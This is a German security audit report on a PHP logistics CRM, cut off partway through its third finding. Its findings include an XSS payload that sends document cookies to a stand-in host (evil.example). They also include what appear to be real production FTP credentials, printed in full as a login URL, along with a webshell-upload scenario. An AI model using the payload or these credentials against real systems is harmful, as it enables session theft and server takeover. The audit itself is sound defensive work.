# Code-Audit — Wenzel WeConnect

Stand: 2026-07-18
Auditumfang: gesamtes Projektverzeichnis (ohne `vendor/`, `.git/`, generierte Assets)
Methodik: manuelle Direktprüfung zentraler Dateien durch den Hauptagenten plus fünf
spezialisierte Teilprüfungen (Auth/Session/2FA, Core/DB/Audit-Layer, HTTP-Controller/Router/Views,
Services/externe Integrationen/Cron, sowie gezieltes Stichproben-Grepping des 59.715 Zeilen
umfassenden Frontcontrollers `public/index.php`). Alle Findings sind mit Datei- und Zeilenangabe
belegt; nichts wurde ohne Codebeleg angenommen.

---

## 1. Management Summary

Wenzel WeConnect ist ein selbst entwickeltes, PHP-8.3-basiertes Backend ohne Framework
("Wenzel Angebots- und Kalkulationstool") für Angebots-, Lead-, Kunden-, Ausschreibungs- und
Umsatzverwaltung eines Logistikunternehmens. Die Codebasis ist funktional sehr reichhaltig
(239 Datenbankmigrationen, ~158 PHP-Dateien außerhalb des Frontcontrollers, ein 59.715 Zeilen
umfassender Monolith `public/index.php`) und wird aktiv weiterentwickelt (70 Commits, tägliche
Änderungen). Bemerkenswert: Das Team führt bereits eigene Dokumente zu Sicherheitsrisiken
(`_docs/security-risiken.md`) und zur Strukturmigration (`_docs/struktur-roadmap.md`), die einen
großen Teil der hier bestätigten Probleme bereits korrekt identifiziert haben — mehrere kritische
Punkte (öffentliches Admin-Setup-Skript, Debug-Endpunkte) wurden nachweislich bereits behoben.

Die wichtigsten neuen bzw. weiterhin offenen Befunde dieses Audits:

- **Kritisch:** Ein produktives FTP-Passwort liegt im Klartext in `.vscode/sftp.json`, ist in der
  Git-Historie versioniert und aktuell noch im Arbeitsverzeichnis vorhanden (FINDING-002).
- **Kritisch:** Der zentrale Rich-Text-Sanitizer `editorjs_html()` lässt HTML-Attribute auf erlaubten
  Tags durch (`strip_tags()` filtert nur Tag-Namen, keine Attribute) und wird nicht nur in
  HTML-Ansichten, sondern auch in **ausgehenden E-Mails** wiederverwendet — ein Stored-XSS-Pfad mit
  breiter Angriffsfläche (FINDING-001).
- **Kritisch (konfigurationsabhängig):** Die `.htaccess` im Projektroot schützt `.env`, `_database`,
  `app`, `tools` etc. nicht explizit vor direktem Zugriff, falls der Webserver-Document-Root auf das
  Projektverzeichnis statt auf `public/` zeigt — ein Szenario, das der Code selbst an anderer Stelle
  ausdrücklich berücksichtigt (FINDING-003).
- **Hoch:** Mehrere Autorisierungslücken, bei denen ein eingeloggter Nutzer ohne die eigentlich nötige
  Berechtigung schreibend oder lesend auf sensible Daten zugreifen kann (Kundennotizen, Signatur-/AD-
  Einstellungen, Lead-Einträge) — Ursache ist ein irreführend benanntes `require_admin()`, das nur
  Login, keine Rolle prüft (FINDING-004 bis 006, 015, 016, systemisch FINDING-017).
- **Hoch:** Frisch gehashte Passwörter landen unredigiert im Audit-/Change-Log (FINDING-007).
- **Hoch:** Kein Brute-Force-Schutz auf Passwort-Login und TOTP-Code-Eingabe (FINDING-008, FINDING-009).
- Positiv: SQL-Injection-Hygiene ist über die gesamte Codebasis hinweg (inkl. des riesigen Monolithen)
  durchgängig stark; CSRF-Schutz ist global und korrekt implementiert; WebAuthn/Passkey-Unterstützung
  ist sorgfältig nach Spezifikation umgesetzt; Datei-Uploads verwenden durchgängig zufällige
  Dateinamen und Typprüfung.

Gesamteinschätzung: **Kritisch** (siehe Abschnitt 6) — nicht wegen struktureller Verwahrlosung,
sondern weil mehrere konkrete, mit vertretbarem Aufwand behebbare Lücken (FINDING-001 bis 003)
bei Ausnutzung zu Accountübernahme, Datenabfluss oder Ausführung von Schadcode im Kontext der
Anwendung führen können. Das Team hat nachweislich die Kompetenz und den Prozess, solche Punkte
zügig zu schließen (siehe bereits erledigte Punkte in `_docs/security-risiken.md`).

---

## 2. Prüfungsumfang

Vollständig geprüft (Datei für Datei gelesen):

- `app/Auth/*` (Auth.php, Totp.php, WebAuthn.php, Cbor.php)
- `app/Core/*` (Database.php, AuditedPDO.php, AuditedPDOStatement.php, Audit.php, Env.php, PageRuntime.php)
- `app/Http/*` (Router.php, routes.php, alle 20 Controller in `Controller/`)
- `app/Views/*` (ViewRenderer.php und alle Templates)
- `app/Admin/Layout.php`, `Ui.php`, `RevenueModule.php`, `lead_detail_view.php`, `lead_master_details.php`
- `app/Services/*` (alle 11 Service-Klassen)
- `app/External/MssqlContacts.php`
- `app/Pdf/SimplePdf.php`, `app/Helpers/helpers.php`, `app/Support/CountryNormalizer.php`, `app/Help/HelpService.php`
- `app/bootstrap.php`
- alle `public/admin/*/index.php`-Wrapper, `public/admin/_direct_bootstrap.php`
- alle 6 `public/cron/*/index.php`-Einstiegspunkte
- `_database/migrations/*.sql` (239 Dateien, strukturell gesichtet), `_database/seeds/*`
- `.htaccess` (Root und `public/`), `.env`, `.gitignore`, `composer.json`, `vendor/composer/installed.json`
- `_docs/security-risiken.md`, `_docs/struktur-roadmap.md` (als Kontext- und Abgleichsquelle)
- `tools/*.php`

Stichprobenartig geprüft (wegen Dateigröße, siehe Abschnitt 3):

- `public/index.php` (59.715 Zeilen, 4,5 MB). Vollständige Grep-Abdeckung für gefährliche Muster
  (`eval`, `exec`, `unserialize`, dynamische Includes, `$_GET`/`$_POST`-Konkatenation in SQL) über die
  gesamte Datei; Volltext gelesen wurden ca. 4–5 % der Datei (mehrere hundert Zeilen an rund 20
  Fundstellen, gezielt um Auth-, Upload-, Mail- und Routing-Logik).
- `_database/migrations/*.sql`: alle Dateinamen und ca. 20 Dateien im Volltext gesichtet
  (frühe Kernmigration, mehrere mittlere und die letzte Migration), Rest nur strukturell
  (Anzahl `CREATE TABLE`/`FOREIGN KEY` projektweit ausgezählt).
- `_readme/*` (288 Dateien): nicht einzeln gelesen, nur als Beleg für Versions-/Changelog-Praxis
  herangezogen (Abschnitt 21).

## 3. Nicht geprüfte oder eingeschränkt geprüfte Bereiche

- **`public/index.php` ist nicht vollständig gelesen worden.** Bei ~1.829 Funktionsdefinitionen und
  ~277 Top-Level-Routenblöcken in dieser einen Datei ist eine Zeile-für-Zeile-Prüfung in diesem
  Auditzyklus nicht möglich gewesen. Die eingesetzte Stichprobenmethode (vollständiges Grepping nach
  gefährlichen Mustern + gezieltes Lesen von Kontextfenstern) deckt Muster mit hoher Konfidenz ab,
  kann aber keine vollständige Abwesenheit von Logikfehlern oder fehlenden Berechtigungsprüfungen in
  den nicht gelesenen ~95 % der Datei garantieren. Zwei der in diesem Audit gefundenen
  Autorisierungslücken (FINDING-004, FINDING-016) wurden nur entdeckt, weil benachbarte Routenblöcke
  manuell verglichen wurden — es ist wahrscheinlich, dass weitere, hier nicht gefundene Lücken
  desselben Musters existieren (siehe FINDING-017, empfohlene automatisierte Nachprüfung).
- **Serverseitige Infrastruktur (Hosting, Webserver-Konfiguration, tatsächlicher Document-Root, TLS-
  Terminierung, Firewall-Regeln, Cloudflare-Zonenkonfiguration) konnte nicht geprüft werden**, da nur
  der Projektcode vorliegt. FINDING-003 und der Hinweis zu Cloudflare-`CF-Connecting-IP`-Vertrauen
  (FINDING-013b) sind daher als konfigurationsabhängige Risiken markiert, nicht als bestätigte
  Kompromittierung.
- **Kein Zugriff auf eine laufende Datenbankinstanz.** Aussagen zu Indizes, tatsächlichen Datenmengen,
  Query-Laufzeiten und produktiven Datenbeständen basieren auf den Migrationsskripten, nicht auf
  `EXPLAIN`-Plänen oder Live-Metriken.
- **Kein automatisiertes Testframework im Projekt gefunden** (siehe Abschnitt 18) — es gibt daher
  keine Testsuite, die während dieses Audits hätte ausgeführt werden können, um Verhalten empirisch
  zu verifizieren. Alle Aussagen sind statische Codeanalyse.
- **`_readme/` (288 Versions-Changelogs) und `docs/helpdesk/*` (Endnutzer-Hilfeartikel)** wurden nicht
  inhaltlich geprüft — sie sind Konsumenten-/Historiendokumentation, kein Anwendungscode.
- **Frontend-JavaScript/CSS unter `public/assets/`** wurde nicht systematisch auf Client-seitige
  Schwachstellen geprüft (Ausnahme: die im Rahmen der View-Prüfung mitgeprüften Inline-Skripte).
- **Laufzeitverhalten unter Last, tatsächliche Produktionskonfiguration (`php.ini`, Webserver) sowie
  ob die im Projekt gefundenen offenen Punkte aus `_docs/security-risiken.md` inzwischen serverseitig
  (statt im Code) gemildert wurden**, konnten nicht verifiziert werden.

---

## 4. Technischer Projektüberblick

**Typ:** Internes CRM-/Kalkulations-/Angebotstool für ein Speditions-/Logistikunternehmen
("Wenzel Logistics", Domain `weconnect.wenzel-logistics.com`), Einzel-Mandant (kein Multi-Tenancy).

**Sprache/Runtime:** PHP ≥ 8.3 (`composer.json`), kein Framework — eigener minimalistischer
Unterbau (eigener Router, eigene PDO-Wrapper, eigenes Session-/Auth-System, eigene
WebAuthn-/CBOR-Implementierung).

**Persistenz:** MySQL/MariaDB (lokal und "remote", siehe `.env`: `DB_HOST`/`DB_HOST_REMOTE`) über
PDO mit eigenem Audit-Wrapper (`AuditedPDO`/`AuditedPDOStatement`), der jede mutierende Query
protokolliert. Schema wird über 239 sequenziell nummerierte SQL-Migrationsdateien unter
`_database/migrations/` verwaltet — **ohne dedizierten Migration-Runner**; die Anwendung heilt
Schema-Abweichungen stattdessen zur Laufzeit selbst (`db_column_exists()`,
`Audit::ensureChangeLogCompatible()` u. Ä.), was das Team selbst als Risiko dokumentiert hat
(`_docs/security-risiken.md`, Punkt 11).

**Externe Systeme:**
- Ein separates MS-SQL-Server-System (externes CRM, `app/External/MssqlContacts.php`) für
  Kontaktdatenabgleich, per PDO/`sqlsrv`-Treiber angebunden.
- Microsoft Graph/365 (OAuth-Login, Mail-Versand/-Empfang, Kalendersynchronisation) — umfangreich in
  `public/index.php` verdrahtet.
- Externe Fachdienste: Nominatim/OSRM (Routenberechnung), EU-VIES (USt-ID-Prüfung), BMWET/EZB
  (Treibstoff-/Wechselkursdaten) — laut Prüfung ausschließlich mit fest kodierten Hostnamen
  angesprochen, nicht mit nutzergesteuerten URLs (kein SSRF-Befund).

**Authentifizierung/Autorisierung:** Sessionbasiert, mit optionalem TOTP-Zweitfaktor
(`spomky-labs/otphp`) und einer selbst implementierten WebAuthn/Passkey-Geräteverifizierung
(`app/Auth/WebAuthn.php`, `Cbor.php`). Rollen-/Berechtigungssystem (`roles`, `permissions`,
`role_permissions`, `user_roles`) seit Migration `094_roles_permissions_system.sql`. Zusätzlich ein
"Trusted-Network"-Konzept (`app/Services/TrustedNetworkService.php`), das Geräteverifizierung für
Zugriffe aus definierten IP-Bereichen/Cloudflare-Edge-IPs überspringen kann.

**PDF-Erzeugung:** primär über `mpdf/mpdf` (v8.3.1) für Angebots-/Ausschreibungs-PDFs, plus eine
handgeschriebene Fallback-Engine `app/Pdf/SimplePdf.php` für einfache Dokumente.

**Einstiegspunkte:**
- `index.php` (Projektroot) → deligiert an `public/index.php` (Fallback für falsch konfigurierten
  Document-Root).
- `public/index.php` — der eigentliche, 59.715 Zeilen umfassende Frontcontroller: lädt Bootstrap,
  Session, CSRF-Prüfung, danach zuerst den neuen Mini-Router (`app/Http/routes.php`), bei keinem
  Treffer Fallback auf hunderte `if ($path === '...')`-Blöcke.
- `public/admin/*/index.php` — physische Wrapper-Dateien (i. d. R. 2–4 Zeilen), die für Hosting-Setups
  existieren, bei denen der Pfad vor dem Rewrite als reale Datei geprüft wird; sie normalisieren
  `REQUEST_URI` und delegieren an `public/index.php`.
- `public/cron/*/index.php` — sechs Cron-Einstiegspunkte (CLI und HTTP, siehe Abschnitt 20).

**Architekturzustand:** Die Anwendung befindet sich **aktiv in einer dokumentierten, schrittweisen
Migration** von einem monolithischen Frontcontroller hin zu einer klassischen
Router/Controller/Service/View-Struktur (`_docs/struktur-roadmap.md`, Phasen 1–10). Zum Zeitpunkt
dieses Audits sind Router (Phase 3), einzelne Controller (RouteDistance, ReferenceDataTools,
Revenue, mehrere Settings-Bereiche, Design-System) sowie eine erste View-Auslagerung (Phase 7,
begonnen bei `revenue/`) umgesetzt; der weit überwiegende Teil der Fachlogik liegt aber weiterhin im
Monolithen.

**Build/Deploy:** Kein CI/CD-Setup im Repository gefunden. Deployment erfolgt laut
`.vscode/sftp.json` per FTP (unverschlüsselt) auf einen Produktivserver — dieselbe Datei enthält ein
Klartext-Passwort und ist in Git versioniert (FINDING-002).

---

## 5. Architekturübersicht

```
Browser
  │
  ▼
.htaccess (Rewrite) ──► index.php (Root-Fallback) ──► public/index.php (Frontcontroller)
                                                            │
                                          ┌─────────────────┼───────────────────────┐
                                          ▼                                         ▼
                                 app/Http/Router.php                   Legacy-Routing (~277 Blöcke,
                                 + app/Http/routes.php                  if ($path === '...') { ... })
                                 (Phase-3-Router, ~50 Routen)                       │
                                          │                                         │
                                          ▼                                         ▼
                                 app/Http/Controller/*  ◄───── (teilweise Duplikate, FINDING-018) ────┐
                                          │                                                            │
                          ┌───────────────┼───────────────┐                                            │
                          ▼               ▼               ▼                                            │
                  app/Services/*   app/Views/*      app/Admin/* (Layout, Ui, RevenueModule)  ◄──────────┘
                          │
                          ▼
              app/Core/Database.php → AuditedPDO/AuditedPDOStatement → MySQL/MariaDB
                          │                                    │
                          ▼                                    ▼
              app/External/MssqlContacts.php          app/Core/Audit.php (change_logs, audit_logs)
              (externes MSSQL-CRM)
```

Session/Auth (`app/Auth/Auth.php`, `Totp.php`, `WebAuthn.php`) und CSRF-Schutz
(`app/Helpers/helpers.php`) liegen quer zu allen Schichten und werden zentral am Anfang von
`public/index.php` (bzw. `_direct_bootstrap.php` für die Wrapper-Routen) durchgesetzt — das ist eine
der sauberer umgesetzten Querschnittsfunktionen der Anwendung.

Die Architektur ist im Kern ein **klassisches "Strangler Fig"-Muster**: alte und neue Struktur
koexistieren bewusst, mit dem Ziel, Routen schrittweise zu migrieren. Das ist ein sinnvoller Ansatz
für ein produktiv laufendes System dieser Größe. Der aktuelle Zwischenzustand hat aber einen realen
Preis: doppelt gepflegte Logik (FINDING-018), inkonsistente Berechtigungsprüfung zwischen alten und
neuen Routen (FINDING-004–006, 015–017) und eine sehr große Prüf-/Verständnisoberfläche für neue
Entwickler.

---

## 6. Gesamtbewertung

| Bereich | Bewertung (0–10) | Kurzbegründung |
|---|---:|---|
| Sicherheit | 4 | Starke Grundmechanismen (CSRF, SQLi-Hygiene, WebAuthn, Passwort-Hashing), aber mehrere kritische/hohe Lücken aktiv ausnutzbar (Secrets in Git, XSS in E-Mails, fehlende Autorisierung, kein Brute-Force-Schutz). |
| Funktionalität | 7 | Umfangreiche, offensichtlich produktiv genutzte Fachlogik; keine grob falschen Kernabläufe gefunden; einzelne Lücken bei Fehlerbehandlung/Idempotenz (Cron-Retries, Env-Fallbacks). |
| Codequalität | 5 | Neue Schicht (`app/*`) ist sauber und konsistent; Monolith ist funktional, aber mit sehr geringer struktureller Trennung (HTML/SQL/Logik vermischt, teils extrem dichte Einzeiler). |
| Wartbarkeit | 4 | 59.715-Zeilen-Datei mit ~1.829 Funktionen ist der dominante Wartungs-Risikofaktor; Doppelimplementierungen zwischen Legacy und neuer Struktur erhöhen Drift-Risiko. |
| Erweiterbarkeit | 5 | Neue Features können bereits sauber in der Zielstruktur entstehen (Router/Controller/Service/View); der Großteil des Bestands ist aber weiterhin nur im Monolithen erweiterbar. |
| Zukunftssicherheit | 6 | Aktuelle PHP-Version, aktuelle Kernabhängigkeiten (mpdf, otphp, endroid/qr-code), aktiv gepflegte Roadmap — aber kein `composer.lock`, kein CI, kein Test-Sicherheitsnetz für Refactorings. |
| Performance | 6 | Keine gravierenden N+1- oder Vollscans in den geprüften Stichproben; PDO mit `EMULATE_PREPARES=false`; keine systematische Performanceprüfung unter Last möglich (siehe Abschnitt 3). |
| Testabdeckung | 0 | Kein Testverzeichnis, kein Testframework, keine CI-Pipeline im Projekt gefunden. |
| Dokumentation | 6 | Ungewöhnlich gute *interne* Prozess-/Risikodokumentation (`_docs/security-risiken.md`, `struktur-roadmap.md`, Helpdesk-Artikel); aber kein API-/Architektur-Onboarding-Dokument, kein zentrales README im Projektroot. |
| Betriebssicherheit | 3 | Kein CI/CD, Deployment über unverschlüsseltes FTP mit versioniertem Klartext-Passwort, kein globaler Security-Header-Satz, kein Migration-Runner, `.env`-Exposition konfigurationsabhängig möglich. |

**Gesamtbewertung: Kritisch.**

Begründung: Nicht, weil die Anwendung insgesamt schlecht gebaut ist — im Gegenteil, zentrale
Sicherheitsmechanismen (CSRF, Passwort-Hashing, WebAuthn, SQL-Parametrisierung) sind überdurchschnittlich
sorgfältig umgesetzt, und das Team hat nachweislich schon mehrere kritische Punkte selbst gefunden und
behoben. Die Einstufung "Kritisch" ergibt sich, weil mindestens drei der hier bestätigten Findings
(FINDING-001 bis 003) bei Ausnutzung zu vollständiger Kompromittierung führen können (Admin-Session-
Übernahme via XSS in E-Mails, Datenbank-/Serverzugriff via geleaktem FTP-Passwort bzw. offengelegter
`.env`) und **kurzfristig behebbar** sind. Nach Schließung der Kritisch/Hoch-Findings ist eine
Neubewertung Richtung "Befriedigend" realistisch.

---

## 7. Kritische Findings

Die folgenden Findings haben Schweregrad Kritisch oder Hoch und sollten vorrangig bearbeitet werden.
Vollständige Beschreibung siehe Abschnitt 8 (Sicherheit) mit derselben Finding-ID.

- **FINDING-001** (Kritisch): Stored XSS über `editorjs_html()`, wiederverwendet u. a. in ausgehenden E-Mails.
- **FINDING-002** (Kritisch): Produktives FTP-Passwort im Klartext in Git versioniert (`.vscode/sftp.json`).
- **FINDING-003** (Kritisch, konfigurationsabhängig): `.env`/Projektdateien ungeschützt bei falschem Document-Root.
- **FINDING-004** (Hoch): Fehlende Berechtigungsprüfung auf `/admin/offers/customer-internal-note` (IDOR).
- **FINDING-005** (Hoch): Lead-Einträge/Kommentare mit nur Lesezugriff (`customers.view`) schreibbar.
- **FINDING-006** (Hoch): `SignatureSettingsController` ohne Berechtigungsprüfung — inkl. AD-Writeback für fremde Nutzer.
- **FINDING-007** (Hoch): Passwort-Hashes landen unredigiert im Audit-/Change-Log.
- **FINDING-008** (Hoch): Kein Brute-Force-Schutz beim Passwort-Login.
- **FINDING-009** (Hoch): Kein Rate-Limit auf TOTP-2FA-Code-Eingabe.
- **FINDING-010** (Hoch): Unauthentifizierte Login-Seite gibt Exception-Details/Dateipfade preis.
- **FINDING-011** (Hoch): Stored-XSS-Risiko durch ungefilterten SVG-Branding-Upload.

---

## 8. Sicherheitsprüfung

### FINDING-001: Stored XSS im zentralen Rich-Text-Renderer `editorjs_html()`

- **Kategorie:** Sicherheit
- **Schweregrad:** Kritisch
- **Status:** Bestätigt
- **Datei:** `app/Helpers/helpers.php`
- **Zeile oder Bereich:** 243–348, insbesondere 254–261
- **Komponente:** Funktion `editorjs_html()` / Closure `$cleanInline`
- **Aufwand:** Mittel

#### Beschreibung

`editorjs_html()` wandelt von Nutzern über den Editor.js-Rich-Text-Editor eingegebenen Inhalt in HTML
um. Der dafür verwendete Inline-Filter dekodiert zunächst HTML-Entities und wendet danach
`strip_tags()` mit einer Allow-List (`<b><i><strong><em><u><br>`) an:

```php
$cleanInline = static function (string $text): string {
    $clean = html_entity_decode($text, ENT_QUOTES | ENT_HTML5, 'UTF-8');
    $clean = str_replace(["\xC2\xA0", '&nbsp;'], ' ', $clean);
    $clean = trim(strip_tags($clean, '<b><i><strong><em><u><br>'));
    return nl2br($clean, false);
};
```

`strip_tags()` entfernt nur nicht erlaubte **Tag-Namen**, nicht aber Attribute auf erlaubten Tags.
Ein Payload wie `<b onmouseover="fetch('https://evil.example/steal?c='+document.cookie)">hover</b>`
übersteht den Filter unverändert und wird später ungeschützt ausgegeben.

#### Auswirkung

Jeder Nutzer, der einen Lead-Eintrag, eine Lead-Beschreibung, einen Angebots-/Ausschreibungskommentar
oder eine Kontaktnotiz anlegen kann, kann Skriptcode hinterlegen, der im Browser jedes Nutzers
ausgeführt wird, der den Datensatz später öffnet — einschließlich Sysadmins/Superadmins. Da derselbe
Renderer auch für **ausgehende HTML-E-Mails** verwendet wird (`wenzel_editorjs_to_html_mail()`,
`public/index.php:22673`, u. a. für Angebots-, Ausschreibungs- und Systemmails), kann derselbe Payload
theoretisch auch in E-Mail-Clients wirksam werden, die HTML/JS aus Mails ausführen (deutlich
seltener, aber nicht auszuschließen bei eingebetteten Web-Views).

#### Nachweis

Verifizierte Ausgabestellen ohne erneute Bereinigung:
- `app/Admin/lead_detail_view.php:365` — `<?= $entryDisplayHtml ?>` mit `$entryDisplayHtml = editorjs_html($entryRaw)` (Zeile 336)
- `app/Admin/lead_master_details.php:61` — Lead-Beschreibung via `wenzel_lead_content_html()` → `editorjs_html()` (`public/index.php:9909-9921`)
- Weiterverwendet für Angebotskommentare (`wenzel_offer_comment_html`, `public/index.php:2090`),
  Ausschreibungstexte (`wenzel_tender_rich_html`, `:12428`), Kontakt-/Buchungsnotizen (`:28881`),
  Angebots-Block-/PDF-Beschreibungen (`:33068`) und HTML-Mailkörper (`:22677`).
- Kein serverseitiges Sanitizing beim Schreiben verifiziert (`app/Http/Controller/LeadController.php:551-589`).

#### Beispiel/Angriffsszenario

1. Ein Nutzer mit reiner Lesezugriff-Berechtigung (siehe FINDING-005, das genau diesen Schreibpfad
   ohne ausreichende Berechtigung öffnet) legt einen Lead-Eintrag mit dem Payload oben an.
2. Ein Sysadmin öffnet den Lead zur Prüfung. Der Payload feuert im Sysadmin-Browserkontext.
3. Das eingeschleuste Skript liest das CSRF-Token aus dem DOM/der Session und sendet im Hintergrund
   authentifizierte Requests (z. B. Anlage eines neuen Admin-Nutzers, Änderung von Berechtigungen) im
   Namen des Sysadmins.

#### Empfehlung

`strip_tags()` durch einen echten, attributsensitiven HTML-Sanitizer ersetzen (z. B. HTMLPurifier)
oder — sauberer, da die Quelle strukturiertes Editor.js-JSON ist — HTML nie aus rohem Text
rekonstruieren, sondern aus den Editor.js-Inline-Marks-Strukturen gezielt eigenes, sicheres Markup
erzeugen (nur `e()`/`htmlspecialchars()` auf reinen Text, `<b>/<i>/<u>` nur synthetisch aus den
Mark-Typen, nie aus rohem HTML). Mindestens: `html_entity_decode()`-Schritt entfernen und zusätzlich
alle Attribute aus erlaubten Tags per Regex/DOM entfernen.

#### Beispielcode

```php
// Statt strip_tags() auf bereits dekodiertem Text:
function editorjs_clean_inline(string $raw): string {
    $dom = new DOMDocument();
    @$dom->loadHTML('<?xml encoding="utf-8"?><div>' . $raw . '</div>', LIBXML_NOERROR);
    $allowed = ['b', 'i', 'strong', 'em', 'u', 'br'];
    $walk = function (DOMNode $node) use (&$walk, $allowed) {
        foreach (iterator_to_array($node->childNodes) as $child) {
            if ($child instanceof DOMElement) {
                if (!in_array(strtolower($child->tagName), $allowed, true)) {
                    // unbekanntes Tag: nur Textinhalt behalten
                    while ($child->firstChild) { $node->insertBefore($child->firstChild, $child); }
                    $node->removeChild($child);
                    continue;
                }
                foreach (iterator_to_array($child->attributes) as $attr) {
                    $child->removeAttribute($attr->name); // ALLE Attribute entfernen
                }
                $walk($child);
            }
        }
    };
    $walk($dom->documentElement);
    return trim($dom->saveHTML($dom->documentElement->firstChild ?? $dom->documentElement));
}
```

#### Abhängigkeiten und Risiken

Betrifft mindestens: Leads, Angebotskommentare, Ausschreibungstexte, Kontakt-/Buchungsnotizen,
Angebots-Blocktexte, System-/Angebots-E-Mails. Da diese Funktion zentral ist, behebt eine einzige,
sorgfältig getestete Änderung alle Ausgabestellen gleichzeitig — Regressionstest über alle genannten
Bereiche empfohlen, da eine zu aggressive Bereinigung legitime Formatierung zerstören könnte.

---

### FINDING-002: Produktives FTP-Passwort im Klartext in Git versioniert

- **Kategorie:** Sicherheit
- **Schweregrad:** Kritisch
- **Status:** Bestätigt
- **Datei:** `.vscode/sftp.json`
- **Zeile oder Bereich:** gesamte Datei
- **Komponente:** Deployment-Konfiguration
- **Aufwand:** Gering (Bereinigung) / Mittel (Git-Historie + Rotation)

#### Beschreibung

`.vscode/sftp.json` enthält Klartext-Zugangsdaten für den Produktivserver:

```json
{
    "name": "Wenzel WeConnectr",
    "host": "54.36.238.149",
    "protocol": "ftp",
    "port": 21,
    "username": "wenzelftp_u",
    "password": "24192419&Vwjm",
    "remotePath": "/httpdocs",
    ...
}
```

Die Datei ist **aktuell im Arbeitsverzeichnis vorhanden und nicht in `.gitignore`
ausgeschlossen** (`.gitignore` enthält `.vscode`, was Neuanlagen verhindert — die Datei war aber
bereits vor Einführung dieser Regel getrackt und bleibt es, `git rm` wurde nie ausgeführt). `git log
--all --oneline -- .vscode/sftp.json` zeigt drei Commits, in denen die Datei verändert wurde. Das ist
exakt der Sachverhalt, den das Team selbst in `_docs/security-risiken.md`, Punkt 3, als "Kritisch"
einstuft — dort aber weiterhin als "offen" markiert.

Zusätzlich: Der Host `54.36.238.149` ist identisch mit `DB_HOST_REMOTE` aus `.env` — das FTP-Konto
liegt also auf demselben Server wie die produktive Datenbank.

#### Auswirkung

Jeder mit Lesezugriff auf das Git-Repository (aktuelle Mitarbeiter, ehemalige Mitarbeiter mit
lokalem Klon, kompromittiertes Entwickler-Notebook, versehentlich öffentlich gemachtes Repo) kann
sich unverschlüsselt per FTP auf den Produktivserver einloggen, beliebige Dateien unter
`/httpdocs` lesen, verändern oder Schadcode (z. B. eine Webshell) hochladen — vollständige
Kompromittierung der Anwendung und potenziell des Servers.

#### Nachweis

Direkt durch `cat .vscode/sftp.json` verifiziert; Git-Historie durch
`git log --all --oneline -- .vscode/sftp.json` bestätigt (3 Commits: "Email einlesen neu", "Reload",
"Start und Einheit Baustein Logistik").

#### Beispiel/Angriffsszenario

Ein ehemaliger freier Mitarbeiter mit einem alten lokalen Klon des Repos verbindet sich mit
`ftp://wenzelftp_u:24192419&Vwjm@54.36.238.149:21`, lädt `public/index.php` herunter, hängt eine
Webshell an und lädt sie zurück — vollständige Remote-Code-Execution auf dem Produktivserver, ohne
jede Anwendungslücke ausnutzen zu müssen.

#### Empfehlung

1. FTP-Passwort sofort beim Hoster rotieren (unabhängig vom Code-Fix — die Historie bleibt sonst
   ein gültiges Credential).
2. `.vscode/sftp.json` aus dem Arbeitsverzeichnis und aus der Git-Historie entfernen
   (`git rm --cached`, danach für vollständige Bereinigung `git filter-repo` oder BFG Repo-Cleaner
   in Absprache mit allen Beteiligten, da das die Historie umschreibt).
3. Deployment auf SFTP/SSH umstellen (siehe auch FINDING-023/Item 13 in `_docs/security-risiken.md`).
4. Lokale Zugangsdaten künftig nur in nicht versionierten Dateien (`.vscode/sftp.json` bereits in
   `.gitignore`, aber Neuanlage prüfen: `.vscode/sftp.local.json` als Muster mit `.example`-Vorlage).

#### Beispielcode

```bash
# 1) Aus dem aktuellen Stand entfernen
git rm --cached .vscode/sftp.json

# 2) Aus der gesamten Historie entfernen (Team-Absprache nötig, schreibt Historie um)
git filter-repo --path .vscode/sftp.json --invert-paths

# 3) Danach: allen Beteiligten force-push + Neuklon kommunizieren, Passwort zuvor rotiert
```

#### Abhängigkeiten und Risiken

Rotation des FTP-Passworts kann laufende Deployments unterbrechen — vorher mit dem Hosting-
Verantwortlichen abstimmen. Historienbereinigung erfordert Koordination aller Entwickler (alte
Klone enthalten das Passwort weiterhin, solange sie nicht neu geklont werden).

---

### FINDING-003: `.env` und Projektverzeichnisse ohne expliziten Schutz bei falschem Document-Root

- **Kategorie:** Sicherheit
- **Schweregrad:** Kritisch (konfigurationsabhängig — siehe Statusfeld)
- **Status:** Potenziell (abhängig von serverseitiger Konfiguration, die nicht geprüft werden konnte)
- **Datei:** `.htaccess` (Projektroot)
- **Zeile oder Bereich:** gesamte Datei
- **Komponente:** Webserver-Routing
- **Aufwand:** Gering

#### Beschreibung

Die `.htaccess` im Projektroot geht ausdrücklich davon aus, dass der Webserver-Document-Root u. U.
versehentlich auf das Projektverzeichnis statt auf `public/` zeigt (Kommentar: *"Falls die Domain auf
das Projektverzeichnis zeigt, trotzdem sauber in /public routen."*, `index.php` im Root hat denselben
Kommentar). Für diesen Fall blockiert sie aber nur drei konkrete Dateinamen
(`debug_500.php`, `install_check.php`, `admin/rewrite-test.php`):

```apache
RewriteRule ^(?:debug_500\.php|install_check\.php|admin/rewrite-test\.php)$ - [R=404,L]
...
RewriteCond %{REQUEST_FILENAME} -f [OR]
RewriteCond %{REQUEST_FILENAME} -d
RewriteRule ^ - [L]
```

Es gibt **keine** `<FilesMatch>`/`Require all denied`-Regel für Punktdateien (`.env`, `.git`) oder für
sensible Verzeichnisse (`_database`, `_docs`, `_readme`, `app`, `tools`, `storage`, `vendor`) — im
Gegensatz zu `public/.htaccess`, die für den Bereich unterhalb von `public/` bereits korrekt
Punktdateien sperrt:

```apache
<FilesMatch "(^\.|\.DS_Store$|Thumbs\.db$|desktop\.ini$)">
    Require all denied
</FilesMatch>
```

Diese Schutzregel gilt aber nur unterhalb von `public/`, nicht im Projektroot.

#### Auswirkung

Falls der Document-Root eines Hosting-/Plesk-/vHost-Setups (jetzt oder durch eine künftige
Fehlkonfiguration) auf das Projektverzeichnis statt auf `public/` zeigt, liefert Apache
`GET /.env` als statische Textdatei aus — inklusive `DB_PASSWORD`, `DB_PASSWORD_REMOTE`,
`MSSQL_CONTACTS_PASSWORD` und aller Cron-/Mail-Zugangsdaten. Ebenso wären `_database/migrations/*.sql`
(vollständiges Schema), `tools/*.php` (siehe FINDING-020) und ggf. `.git/` direkt erreichbar.

#### Nachweis

`grep -n "F,L\|_docs\|_database\|_readme\|storage\|vendor\|\.git" .htaccess` liefert keine Treffer —
es existiert keine Deny-Regel für diese Pfade im Root. Das Verhalten wurde als reales, vom Team selbst
erkanntes Risiko in `_docs/security-risiken.md`, Punkt 14, dokumentiert und ist dort weiterhin als
"offen" markiert. Ob der produktive vHost aktuell korrekt auf `public/` zeigt, konnte im Rahmen
dieses Code-Audits **nicht verifiziert werden** (kein Zugriff auf die Serverkonfiguration) — daher
